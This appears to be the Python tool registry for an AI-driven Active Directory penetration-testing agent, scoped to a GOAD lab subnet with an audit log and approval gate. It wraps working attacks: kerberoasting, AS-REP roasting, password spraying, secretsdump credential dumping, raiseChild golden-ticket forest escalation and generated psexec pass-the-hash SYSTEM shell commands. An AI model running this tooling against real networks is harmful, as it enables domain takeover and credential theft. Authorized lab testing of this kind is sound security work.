"""Tool registry for the agent.

Each tool is a thin, auditable wrapper around a real offensive-security
binary installed in the project venv (bloodhound-python, nxc, impacket's
GetUserSPNs.py / secretsdump.py), plus the in-process pathfinder.

Safety invariants enforced here (independent of what the model says):
  * assert_in_scope(): any target IP must be inside config.LAB_SUBNET.
  * No shell=True anywhere; every command is a list of args, so nothing
    the model emits can be interpreted as shell syntax.
  * Every executed command is written to data/session.log with a UTC
    timestamp -- a full audit trail of what the agent actually ran.
  * The orchestrator still asks you to approve each call before it runs;
    these checks are the second line of defence, not the first.
"""
from __future__ import annotations

import datetime as _dt
import glob
import ipaddress
import json
import os
import re
import shlex
import shutil
import socket
import struct
import subprocess
import time as _time
from pathlib import Path
from typing import Any, Callable

from . import config
from .pathfinding import AttackGraph

_GRAPH: AttackGraph | None = None  # cached after first collect/load


# --- guardrails ------------------------------------------------------------
class ScopeError(Exception):
    pass


def assert_in_scope(ip: str) -> str:
    net = ipaddress.ip_network(config.LAB_SUBNET, strict=False)
    try:
        addr = ipaddress.ip_address(ip)
    except ValueError as e:
        raise ScopeError(f"{ip!r} is not a valid IP address") from e
    if addr not in net:
        raise ScopeError(
            f"REFUSED: {ip} is outside the lab scope {config.LAB_SUBNET}. "
            "This agent only operates against the authorized GOAD range."
        )
    return ip


# --- Kerberos clock skew, without touching the system clock ----------------
# We read the DC's time over NTP (no root, no deps) and run only the Kerberos
# tools under `faketime`, so the local system clock is never modified.
_TIME_OFFSET = {"dc": "", "offset": 0.0, "ts": 0.0}


def _dc_time_offset(dc_ip: str, timeout: float = 3.0) -> float:
    """Seconds the DC clock is ahead of ours (SNTP query to the DC)."""
    NTP_EPOCH = 2208988800
    pkt = b"\x1b" + 47 * b"\x00"
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    try:
        t0 = _time.time()
        s.sendto(pkt, (dc_ip, 123))
        data, _ = s.recvfrom(48)
        t3 = _time.time()
    finally:
        s.close()
    secs = struct.unpack("!I", data[40:44])[0] - NTP_EPOCH
    frac = struct.unpack("!I", data[44:48])[0] / 2 ** 32
    return (secs + frac) - ((t0 + t3) / 2)


def _kerb_prefix(dc_ip: str) -> list[str]:
    """faketime prefix aligning this process to the DC clock, or [] if faketime
    is absent, the DC's NTP is unreachable, or the skew is negligible."""
    ft = shutil.which("faketime")
    if not ft:
        return []
    c = _TIME_OFFSET
    if c["dc"] != dc_ip or (_time.time() - c["ts"]) > 120:
        try:
            c["offset"], c["dc"], c["ts"] = _dc_time_offset(dc_ip), dc_ip, _time.time()
        except Exception:  # noqa: BLE001  (NTP blocked, etc.)
            return []
    if abs(c["offset"]) < 60:
        return []
    # libfaketime -f wants an absolute start time (@YYYY-MM-DD hh:mm:ss), not a
    # bare seconds offset. Shift local wall-clock by the measured DC offset.
    dc_dt = _dt.datetime.now() + _dt.timedelta(seconds=c["offset"])
    return [ft, "-f", dc_dt.strftime("@%Y-%m-%d %H:%M:%S")]


def _log(line: str) -> None:
    ts = _dt.datetime.now(_dt.timezone.utc).isoformat()
    with open(config.SESSION_LOG, "a", encoding="utf-8") as fh:
        fh.write(f"{ts}  {line}\n")


def _run(cmd: list[str], cwd: Path | None = None,
         filter_markers: tuple[str, ...] | None = None,
         timeout: int | None = None) -> dict[str, Any]:
    """Run a command (no shell), capture output, enforce a timeout.

    filter_markers: for very noisy tools (e.g. password spray), keep only the
    lines that contain one of these markers -- so meaningful hits survive no
    matter where they fall in thousands of lines. Full output still goes to
    the session log.
    """
    tmo = timeout or config.TOOL_TIMEOUT
    _log("EXEC: " + " ".join(shlex.quote(c) for c in cmd))
    try:
        proc = subprocess.run(
            cmd, cwd=str(cwd) if cwd else None,
            capture_output=True, text=True, timeout=tmo,
        )
    except subprocess.TimeoutExpired:
        _log(f"TIMEOUT after {tmo}s")
        return {"ok": False, "error": f"timed out after {tmo}s (likely DNS/name "
                "resolution to the lab DC -- run scripts/lab-hosts.sh)"}
    except FileNotFoundError as e:
        return {"ok": False, "error": f"binary not found: {e}. Run scripts/setup.sh?"}
    out = (proc.stdout or "") + (("\n[stderr]\n" + proc.stderr) if proc.stderr else "")
    out = out.strip()
    _log(f"EXIT {proc.returncode}")
    if out:
        _log("OUTPUT:\n" + out)  # full output -> audit trail
    if filter_markers:
        lines = out.splitlines()
        kept = [l for l in lines if any(m in l for m in filter_markers)]
        out = ("\n".join(kept) if kept
               else "(no matching lines; nothing succeeded)")
        out += f"\n[filtered: {len(kept)}/{len(lines)} lines; full output in session.log]"
    elif len(out) > 6000:
        out = out[:6000] + "\n...[output truncated; full output in session.log]"
    return {"ok": proc.returncode == 0, "returncode": proc.returncode, "output": out}


def _bin(name: str) -> str:
    """Prefer the venv copy of a tool, fall back to PATH."""
    cand = config.VENV_BIN / name
    return str(cand) if cand.exists() else name


# --- tool implementations --------------------------------------------------
def collect_bloodhound(domain: str, dc_ip: str, username: str, password: str,
                       dc_host: str = "", collection_method: str = "All") -> dict:
    """Run bloodhound-python against the DC and build the attack graph.

    collection_method defaults to "All" so we also gather the session and
    local-admin edges the pathfinder reasons over (DCOnly would miss them).
    dc_host is the DC's FQDN (e.g. winterfell.north.sevenkingdoms.local); if
    omitted, bloodhound-python resolves the DC via the DC's own DNS (-ns).
    """
    assert_in_scope(dc_ip)
    cmd = [
        _bin("bloodhound-python"), "-d", domain, "-u", username, "-p", password,
        "-ns", dc_ip, "-c", collection_method,
    ]
    if dc_host:
        cmd += ["-dc", dc_host]
    res = _run(cmd, cwd=config.BH_DIR)
    if res["ok"]:
        global _GRAPH
        try:
            _GRAPH = AttackGraph(config.BH_DIR)
            res["graph"] = _GRAPH.stats()
        except Exception as e:  # noqa: BLE001
            res["graph_error"] = str(e)
    return res


def find_shortest_path(start: str = "", target: str = "Domain Admins", **kwargs) -> dict:
    """Shortest lateral-movement path from `start` principal to `target`."""
    start = start or kwargs.get("source") or kwargs.get("user") or kwargs.get("principal") or ""
    target = target or kwargs.get("to") or "Domain Admins"
    if not start:
        return {"ok": False, "error": "start principal required (e.g. 'rickon.stark')"}
    global _GRAPH
    if _GRAPH is None:
        try:
            _GRAPH = AttackGraph(config.BH_DIR)
        except Exception as e:  # noqa: BLE001
            return {"ok": False, "error": f"no BloodHound data loaded yet ({e}). "
                    "Run collect_bloodhound first."}
    return _GRAPH.shortest_path(start, target)


def enum_host(target_ip: str, username: str = "", password: str = "",
              protocol: str = "smb") -> dict:
    """Enumerate a host with netexec (nxc): shares, users, auth check."""
    assert_in_scope(target_ip)
    cmd = [_bin("nxc"), protocol, target_ip]
    if username:
        cmd += ["-u", username, "-p", password, "--shares"]
    return _run(cmd)


def discover_hosts(subnet: str = "", protocol: str = "smb", **kwargs) -> dict:
    """Sweep the lab subnet with netexec to find live hosts, their names, the
    AD domain, and which host is the Domain Controller (DC:True). Start here --
    do not assume IPs. Defaults to the lab subnet if none is given."""
    subnet = subnet or kwargs.get("cidr") or kwargs.get("range") or config.LAB_SUBNET
    net = ipaddress.ip_network(subnet, strict=False)
    lab = ipaddress.ip_network(config.LAB_SUBNET, strict=False)
    if not (net == lab or net.subnet_of(lab)):
        raise ScopeError(f"REFUSED: {subnet} is outside the lab scope {config.LAB_SUBNET}.")
    return _run([_bin("nxc"), protocol, subnet], filter_markers=("SMB", "[*]", "[+]"))


def find_privileged_accounts(**_ignored) -> dict:
    """From collected BloodHound data, list high-value targets: effective
    Domain Admins and accounts that are local admin on a computer (AdminTo) --
    e.g. local admins on a DC, which are as good as Domain Admin."""
    global _GRAPH
    if _GRAPH is None:
        try:
            _GRAPH = AttackGraph(config.BH_DIR)
        except Exception as e:  # noqa: BLE001
            return {"ok": False, "error": f"no data yet ({e}); run collect_bloodhound first"}
    import networkx as nx
    G = _GRAPH.g
    da = _GRAPH.resolve("Domain Admins")
    admins, local = [], []
    if da:
        for n in G.nodes:
            if G.nodes[n].get("kind") == "user" and n != da and nx.has_path(G, n, da):
                admins.append(G.nodes[n].get("name"))
    for a, b, d in G.edges(data=True):
        if d.get("type") == "AdminTo" and G.nodes[b].get("kind") == "computer":
            local.append(f"{G.nodes[a].get('name')} -> AdminTo -> {G.nodes[b].get('name')}")
    return {"ok": True, "domain_admins": admins[:40],
            "local_admins_of_computers": local[:40]}


def check_credential(target_ip: str = "", username: str = "", password: str = "",
                     protocol: str = "smb", **kwargs) -> dict:
    """Validate ONE credential against a host (single attempt -> no lockout).
    Use this to confirm a pivot account instead of a noisy spray. netexec
    marks local admin as '(Pwn3d!)'."""
    target_ip = target_ip or kwargs.get("target") or kwargs.get("ip") or ""
    password = password or kwargs.get("passwd") or ""
    if not (target_ip and username):
        return {"ok": False, "error": "target_ip and username required"}
    assert_in_scope(target_ip)
    cmd = [_bin("nxc"), protocol, target_ip, "-u", username, "-p", password]
    res = _run(cmd, filter_markers=("[+]", "[-]", "Pwn3d"))
    out = res.get("output") or ""
    res["admin"] = "Pwn3d" in out          # local admin on the target
    res["valid"] = "[+]" in out            # credential authenticates
    if res["admin"]:
        res["verdict"] = (f"{username} is LOCAL ADMIN on {target_ip} (Pwn3d!) -- "
                          "you can dump_secrets here.")
    elif res["valid"]:
        res["verdict"] = (f"{username} is a VALID credential on {target_ip} but NOT "
                          "local admin (no Pwn3d!). Do NOT dump_secrets with it; "
                          "it is not a pivot to the DC.")
    else:
        res["verdict"] = f"{username} did NOT authenticate on {target_ip}."
    return res


def kerberoast(domain: str, dc_ip: str, username: str, password: str) -> dict:
    """Request Kerberoastable SPN tickets (impacket GetUserSPNs -request)."""
    assert_in_scope(dc_ip)
    out_file = config.LOOT_DIR / "kerberoast_hashes.txt"
    cmd = _kerb_prefix(dc_ip) + [
        _bin("GetUserSPNs.py"), f"{domain}/{username}:{password}",
        "-dc-ip", dc_ip, "-request", "-outputfile", str(out_file),
    ]
    res = _run(cmd)
    res["hashes_file"] = str(out_file)
    return res


def dump_secrets(target_ip: str = "", domain: str = "", username: str = "",
                 password: str = "", **kwargs) -> dict:
    """Dump secrets (hashes incl. krbtgt) from a host where your account is
    LOCAL ADMIN -- confirm with check_credential ('Pwn3d!') first (impacket
    secretsdump). Only works against hosts you administer."""
    target_ip = target_ip or kwargs.get("target") or kwargs.get("ip") or ""
    username = username or kwargs.get("user") or ""
    password = password or kwargs.get("passwd") or ""
    domain = domain or kwargs.get("dom") or ""
    if not domain:  # infer from the collected data so the model need not supply it
        global _GRAPH
        try:
            if _GRAPH is None:
                _GRAPH = AttackGraph(config.BH_DIR)
            from collections import Counter
            doms = Counter()
            for n in _GRAPH.g.nodes:
                nm = _GRAPH.g.nodes[n].get("name", "")
                if "@" in nm:
                    doms[nm.split("@", 1)[1].lower()] += 1
            domain = (doms.most_common(1)[0][0] if doms else config.DEFAULT_DOMAIN)
        except Exception:  # noqa: BLE001
            domain = config.DEFAULT_DOMAIN
    if not (target_ip and username):
        return {"ok": False, "error": "target_ip and username required"}
    assert_in_scope(target_ip)
    cmd = [_bin("secretsdump.py"), f"{domain}/{username}:{password}@{target_ip}"]
    res = _run(cmd)
    if res.get("output"):
        (config.LOOT_DIR / f"secretsdump_{target_ip}.txt").write_text(res["output"])
    return res


def asreproast(domain: str, dc_ip: str, username: str, password: str) -> dict:
    """AS-REP roast: dump AS-REP hashes of accounts with pre-auth disabled
    (impacket GetNPUsers). Writes crackable hashes to loot."""
    assert_in_scope(dc_ip)
    out_file = config.LOOT_DIR / "asrep_hashes.txt"
    cmd = _kerb_prefix(dc_ip) + [
        _bin("GetNPUsers.py"), f"{domain}/{username}:{password}",
        "-dc-ip", dc_ip, "-request", "-outputfile", str(out_file),
    ]
    res = _run(cmd)
    res["hashes_file"] = str(out_file)
    return res


def _infer_format(hashfile: str) -> str:
    try:
        head = open(hashfile, "r", encoding="utf-8", errors="ignore").read(64)
    except OSError:
        return "krb5tgs"
    return "krb5asrep" if "krb5asrep" in head else "krb5tgs"


def crack_hashes(hash_format: str = "", hashfile: str = "", **_ignored) -> dict:
    """Crack kerberoast/AS-REP hashes with John and the seeded wordlist.

    Robust to loose arguments: if no specific file is given it cracks whatever
    roast output exists; the format is inferred from the file when not stated.
    Always uses the project's seeded wordlist (any model-supplied wordlist path
    is ignored on purpose).
    """
    if not os.path.exists(config.WORDLIST):
        return {"ok": False, "error": f"wordlist not found: {config.WORDLIST}"}

    targets: list[str] = []
    if hashfile and os.path.exists(hashfile):
        targets = [hashfile]
    else:
        for fn in ("kerberoast_hashes.txt", "asrep_hashes.txt"):
            p = config.LOOT_DIR / fn
            if p.exists():
                targets.append(str(p))
    if not targets:
        return {"ok": False, "error": "no hash files found; run kerberoast/asreproast first"}

    chunks = []
    for hf in targets:
        fmt = hash_format or _infer_format(hf)
        _run([_bin("john"), f"--wordlist={config.WORDLIST}", f"--format={fmt}", hf])
        show = _run([_bin("john"), "--show", f"--format={fmt}", hf])
        chunks.append(f"[{fmt}] {os.path.basename(hf)}\n{show.get('output', '')}")
    return {"ok": True, "output": "\n\n".join(chunks)}


def _write_userlist() -> int:
    matches = sorted(glob.glob(str(config.BH_DIR / "*_users.json")))
    if not matches:
        return 0
    with open(matches[-1], "r", encoding="utf-8") as fh:
        doc = json.load(fh)
    names = set()
    for u in doc.get("data", []):
        p = u.get("Properties", {}) or {}
        s = p.get("samaccountname") or (p.get("name", "").split("@")[0])
        if s and not s.endswith("$"):
            names.add(s)
    config.USERS_FILE.write_text("\n".join(sorted(names)) + "\n")
    return len(names)


def password_spray(target_ip: str = "", protocol: str = "smb",
                   userfile: str = "", passwordfile: str = "",
                   users: str = "", **kwargs) -> dict:
    """Spray the seeded weak-password wordlist across domain users with netexec.
    Reports valid creds and '(Pwn3d!)' where a cred is local admin.

    Pass `users` (comma-separated names, e.g. the DC-admins from
    find_privileged_accounts) to target ONLY those accounts -- strongly
    preferred, as it is fast and avoids locking out the whole domain.
    Otherwise it sprays every user from the collected data.
    """
    # tolerate common arg-name variants a model may use
    target_ip = (target_ip or kwargs.get("target") or kwargs.get("dc_ip")
                 or kwargs.get("ip") or "")
    users = users or kwargs.get("usernames") or kwargs.get("user") or ""
    if not target_ip:
        return {"ok": False, "error": "target_ip required (the DC IP, e.g. 192.168.10.11)"}
    assert_in_scope(target_ip)
    if users:
        names = [u.strip().split("@")[0].split("\\")[-1]
                 for u in (users.split(",") if isinstance(users, str) else users)
                 if str(u).strip()]
        uf = str(config.DATA_DIR / "spray_users.txt")
        Path(uf).write_text("\n".join(names) + "\n")
    else:
        uf = userfile or str(config.USERS_FILE)
    if not os.path.exists(uf):
        if not _write_userlist():
            return {"ok": False, "error": "no user list; run collect_bloodhound first"}
    pf = passwordfile or str(config.WORDLIST)
    if not os.path.exists(pf):
        return {"ok": False, "error": f"wordlist not found: {pf}"}
    cmd = [_bin("nxc"), protocol, target_ip, "-u", uf, "-p", pf,
           "--continue-on-success"]
    return _run(cmd, filter_markers=("[+]", "Pwn3d"))


def enumerate_trusts() -> dict:
    """List domain trusts from the collected BloodHound data.

    Lets the agent 'see' a parent/forest-root domain (e.g. north ->
    sevenkingdoms) that is a candidate for child-to-parent escalation.
    The graph pathfinder does NOT model trust abuse, so this is how the
    agent learns the parent exists.
    """
    import glob
    matches = sorted(glob.glob(str(config.BH_DIR / "*_domains.json")))
    if not matches:
        return {"ok": False, "error": "no domains data yet; run collect_bloodhound first"}
    dirmap = {0: "Disabled", 1: "Inbound", 2: "Outbound", 3: "Bidirectional"}
    with open(matches[-1], "r", encoding="utf-8") as fh:
        doc = json.load(fh)
    trusts = []
    for dom in doc.get("data", doc.get("domains", [])):
        src = (dom.get("Properties") or {}).get("name", "?")
        for t in dom.get("Trusts", []) or []:
            trusts.append({
                "from": src,
                "to": t.get("TargetDomainName") or t.get("targetdomainname"),
                "direction": dirmap.get(t.get("TrustDirection"), t.get("TrustDirection")),
                "transitive": t.get("IsTransitive"),
            })
    return {"ok": True, "trusts": trusts,
            "note": "A parent/forest-root trust is a child-to-parent escalation "
                    "candidate once you hold Domain Admin in the child domain "
                    "(see escalate_to_parent)."}


def escalate_to_parent(child_domain: str, child_admin: str, password: str = "",
                       parent_dc_ip: str = "", nthash: str = "", **kwargs) -> dict:
    """Child-to-parent forest escalation via impacket raiseChild.py.

    Requires Domain Admin (or DC admin) in the child domain, supplied either as
    a password or an NT hash (pass-the-hash, e.g. one recovered by dump_secrets).
    Automates: dump child krbtgt -> forge a golden ticket with the forest-root
    Enterprise Admins SID history -> act against the parent DC.
    """
    parent_dc_ip = parent_dc_ip or kwargs.get("parent_dc") or kwargs.get("dc_ip") or ""
    nthash = nthash or kwargs.get("hash") or ""
    assert_in_scope(parent_dc_ip)
    # No -target-exec: that tries to PsExec a shell on the parent DC and hangs.
    # Without it, raiseChild DCSyncs the child krbtgt, forges a golden ticket
    # with the parent Enterprise Admins SID, and dumps the parent hashes -- which
    # proves forest-root compromise and returns cleanly.
    cmd = _kerb_prefix(parent_dc_ip) + [_bin("raiseChild.py")]
    if nthash:
        cmd += ["-hashes", f":{nthash}", f"{child_domain}/{child_admin}"]
    else:
        cmd += [f"{child_domain}/{child_admin}:{password}"]
    # Short timeout: a DNS/name-resolution stall should fail in ~3 min, not 10.
    res = _run(cmd, timeout=200)
    out = res.get("output") or ""
    if res.get("output"):
        (config.LOOT_DIR / "raisechild_parent.txt").write_text(out)
    # raiseChild exits 0 even on a failed logon, so judge by the output itself.
    if "STATUS_LOGON_FAILURE" in out or "Kerberos SessionError" in out:
        res["ok"] = False
        res["verdict"] = ("Auth failed. The account NAME must match ITS OWN NT hash "
                          "-- do not mix. Use child_admin='Administrator' with the "
                          "north Administrator NT hash (the Administrator:500 line "
                          "from dump_secrets).")
        res["hint"] = ("If it instead times out, name resolution is missing: run "
                       "'sudo bash scripts/lab-hosts.sh' once.")
    elif "Target User account name" in out or "Enterprise Admin SID is" in out:
        res["ok"] = True
        # Pull the forest-root Administrator NT hash so we can hand the operator a
        # ready-to-run pass-the-hash shell on the root DC.
        parent_domain = child_domain.split(".", 1)[1] if "." in child_domain else child_domain
        m = re.search(
            re.escape(parent_domain) + r"/Administrator:500:[a-f0-9]{32}:([a-f0-9]{32}):::",
            out, re.I)
        if not m:  # fallback: the last Administrator:500 line in the dump
            allm = re.findall(r"Administrator:500:[a-f0-9]{32}:([a-f0-9]{32}):::", out, re.I)
            nt = allm[-1] if allm else ""
        else:
            nt = m.group(1)
        if nt and parent_dc_ip:
            tgt = f"{parent_domain}/Administrator@{parent_dc_ip}"
            phash = f"-hashes :{nt}"
            proof = f'{_bin("wmiexec.py")} {phash} {tgt} "whoami && hostname"'
            shell = f'{_bin("psexec.py")} {phash} {tgt}'
            # psexec = reliable interactive NT AUTHORITY\SYSTEM shell on a DC;
            # interactive wmiexec often stalls on a signing-required DC.
            res["admin_shell_command"] = shell
            res["proof_command"] = proof
            shell_line = (
                f"\nYou now have NT hashes for the forest root. To act as "
                f"Administrator on the root DC ({parent_dc_ip}):\n"
                f"  quick proof (runs one command, no hang):\n    {proof}\n"
                f"  interactive SYSTEM shell:\n    {shell}\n"
                "Use psexec.py (service-based, works through SMB signing); "
                "interactive wmiexec.py tends to stall on a DC. smbexec.py is "
                "another fallback.")
        else:
            shell_line = ""
        res["verdict"] = ("FOREST ROOT COMPROMISED. raiseChild forged a golden ticket "
                          "with the forest Enterprise Admins SID and dumped the "
                          "forest-root (" + parent_domain + ") krbtgt and Administrator "
                          "hashes. The entire forest is owned -- the objective is "
                          "complete. Reply with exactly: TASK COMPLETE." + shell_line)
    else:
        res["verdict"] = "Unclear result -- read the output in session.log."
    return res


# --- registry: name -> (callable, json-schema for the model) ---------------
REGISTRY: dict[str, Callable[..., dict]] = {
    "discover_hosts": discover_hosts,
    "collect_bloodhound": collect_bloodhound,
    "find_shortest_path": find_shortest_path,
    "find_privileged_accounts": find_privileged_accounts,
    "check_credential": check_credential,
    "enum_host": enum_host,
    "kerberoast": kerberoast,
    "asreproast": asreproast,
    "crack_hashes": crack_hashes,
    "password_spray": password_spray,
    "dump_secrets": dump_secrets,
    "enumerate_trusts": enumerate_trusts,
    "escalate_to_parent": escalate_to_parent,
}

SCHEMAS: list[dict[str, Any]] = [
    {"type": "function", "function": {
        "name": "discover_hosts",
        "description": "Sweep the lab subnet to find live hosts, their names, the "
                       "AD domain, and which is the Domain Controller (DC:True). "
                       "Run this FIRST to learn the DC IP and domain -- never assume them.",
        "parameters": {"type": "object", "properties": {
            "subnet": {"type": "string", "description": "CIDR; omit to use the lab subnet"},
        }, "required": []}}},
    {"type": "function", "function": {
        "name": "find_privileged_accounts",
        "description": "List high-value targets from collected data: effective "
                       "Domain Admins and accounts that are local admin on a "
                       "computer (AdminTo) -- use this to pick a DC-admin to pivot to.",
        "parameters": {"type": "object", "properties": {}}}},
    {"type": "function", "function": {
        "name": "collect_bloodhound",
        "description": "Collect Active Directory data from the domain controller "
                       "using bloodhound-python and build the attack graph. Run "
                       "this first before find_shortest_path.",
        "parameters": {"type": "object", "properties": {
            "domain": {"type": "string", "description": "AD domain, e.g. north.sevenkingdoms.local"},
            "dc_ip": {"type": "string", "description": "Domain controller IP in the lab subnet"},
            "username": {"type": "string"}, "password": {"type": "string"},
            "dc_host": {"type": "string", "description": "optional DC FQDN, e.g. winterfell.north.sevenkingdoms.local"},
        }, "required": ["domain", "dc_ip", "username", "password"]}}},
    {"type": "function", "function": {
        "name": "find_shortest_path",
        "description": "Find the shortest lateral-movement/privesc path from a "
                       "starting principal (user/computer/group) to a target "
                       "(default 'Domain Admins'). Requires collected data.",
        "parameters": {"type": "object", "properties": {
            "start": {"type": "string", "description": "Owned principal, e.g. a username or computer"},
            "target": {"type": "string", "description": "Goal node, default 'Domain Admins'"},
        }, "required": ["start"]}}},
    {"type": "function", "function": {
        "name": "check_credential",
        "description": "Validate ONE username/password against a host in a single "
                       "attempt (no lockout, unlike password_spray). Use to confirm "
                       "a pivot account; '(Pwn3d!)' means it is local admin there.",
        "parameters": {"type": "object", "properties": {
            "target_ip": {"type": "string"}, "username": {"type": "string"},
            "password": {"type": "string"},
            "protocol": {"type": "string", "enum": ["smb", "winrm", "ldap", "mssql"]},
        }, "required": ["target_ip", "username", "password"]}}},
    {"type": "function", "function": {
        "name": "enum_host",
        "description": "Enumerate a lab host with netexec (nxc): check creds and "
                       "list SMB shares. Target IP must be inside the lab subnet.",
        "parameters": {"type": "object", "properties": {
            "target_ip": {"type": "string"},
            "username": {"type": "string"}, "password": {"type": "string"},
            "protocol": {"type": "string", "enum": ["smb", "winrm", "ldap", "mssql"],
                          "description": "default smb"},
        }, "required": ["target_ip"]}}},
    {"type": "function", "function": {
        "name": "kerberoast",
        "description": "Request Kerberoastable service-account tickets via "
                       "impacket GetUserSPNs; writes crackable hashes to loot.",
        "parameters": {"type": "object", "properties": {
            "domain": {"type": "string"}, "dc_ip": {"type": "string"},
            "username": {"type": "string"}, "password": {"type": "string"},
        }, "required": ["domain", "dc_ip", "username", "password"]}}},
    {"type": "function", "function": {
        "name": "dump_secrets",
        "description": "Dump credentials from a host you have rights on, via "
                       "impacket secretsdump. Target IP must be inside the lab subnet.",
        "parameters": {"type": "object", "properties": {
            "target_ip": {"type": "string"}, "domain": {"type": "string"},
            "username": {"type": "string"}, "password": {"type": "string"},
        }, "required": ["target_ip", "domain", "username", "password"]}}},
    {"type": "function", "function": {
        "name": "asreproast",
        "description": "AS-REP roast accounts with Kerberos pre-auth disabled "
                       "(impacket GetNPUsers); writes crackable hashes to loot.",
        "parameters": {"type": "object", "properties": {
            "domain": {"type": "string"}, "dc_ip": {"type": "string"},
            "username": {"type": "string"}, "password": {"type": "string"},
        }, "required": ["domain", "dc_ip", "username", "password"]}}},
    {"type": "function", "function": {
        "name": "crack_hashes",
        "description": "Crack previously-roasted hashes with John using the seeded "
                       "wordlist. Call with NO arguments to crack all roast output "
                       "(kerberoast + AS-REP); the format is auto-detected.",
        "parameters": {"type": "object", "properties": {
            "hash_format": {"type": "string", "enum": ["krb5tgs", "krb5asrep"],
                             "description": "optional; omit to crack everything"},
        }, "required": []}}},
    {"type": "function", "function": {
        "name": "password_spray",
        "description": "Spray the seeded weak-password list across ALL domain users "
                       "with netexec to find valid creds and local-admin access "
                       "('Pwn3d!'). This is how you discover a Domain Admin with a "
                       "weak password. Target the DC (192.168.10.11 for north).",
        "parameters": {"type": "object", "properties": {
            "target_ip": {"type": "string", "description": "usually the DC, e.g. 192.168.10.11"},
            "users": {"type": "string", "description": "comma-separated usernames to target (e.g. the DC-admins); strongly preferred over spraying everyone"},
            "protocol": {"type": "string", "enum": ["smb", "ldap", "winrm"], "description": "default smb"},
        }, "required": ["target_ip"]}}},
    {"type": "function", "function": {
        "name": "enumerate_trusts",
        "description": "List domain trusts from collected data to reveal a "
                       "parent/forest-root domain (e.g. north -> sevenkingdoms). "
                       "Use this when the goal is the root domain, to confirm a "
                       "child-to-parent escalation path exists.",
        "parameters": {"type": "object", "properties": {}}}},
    {"type": "function", "function": {
        "name": "escalate_to_parent",
        "description": "Child-to-parent forest escalation (impacket raiseChild). "
                       "Use after you control a child Domain/DC admin and a parent "
                       "trust exists. Supply either a password or an NT hash "
                       "(from dump_secrets). Owns the forest-root DC.",
        "parameters": {"type": "object", "properties": {
            "child_domain": {"type": "string", "description": "e.g. north.sevenkingdoms.local"},
            "child_admin": {"type": "string", "description": "a Domain/DC admin you control, e.g. Administrator"},
            "password": {"type": "string", "description": "the account's password (or use nthash)"},
            "nthash": {"type": "string", "description": "NT hash for pass-the-hash (alternative to password)"},
            "parent_dc_ip": {"type": "string", "description": "forest-root DC IP, e.g. 192.168.10.10"},
        }, "required": ["child_domain", "child_admin", "parent_dc_ip"]}}},
]


def preview(name: str, args: dict[str, Any]) -> str:
    """Human-readable preview of what a tool call will do (for the approval gate)."""
    redacted = {k: ("***" if "pass" in k.lower() else v) for k, v in args.items()}
    return f"{name}({json.dumps(redacted, ensure_ascii=False)})"
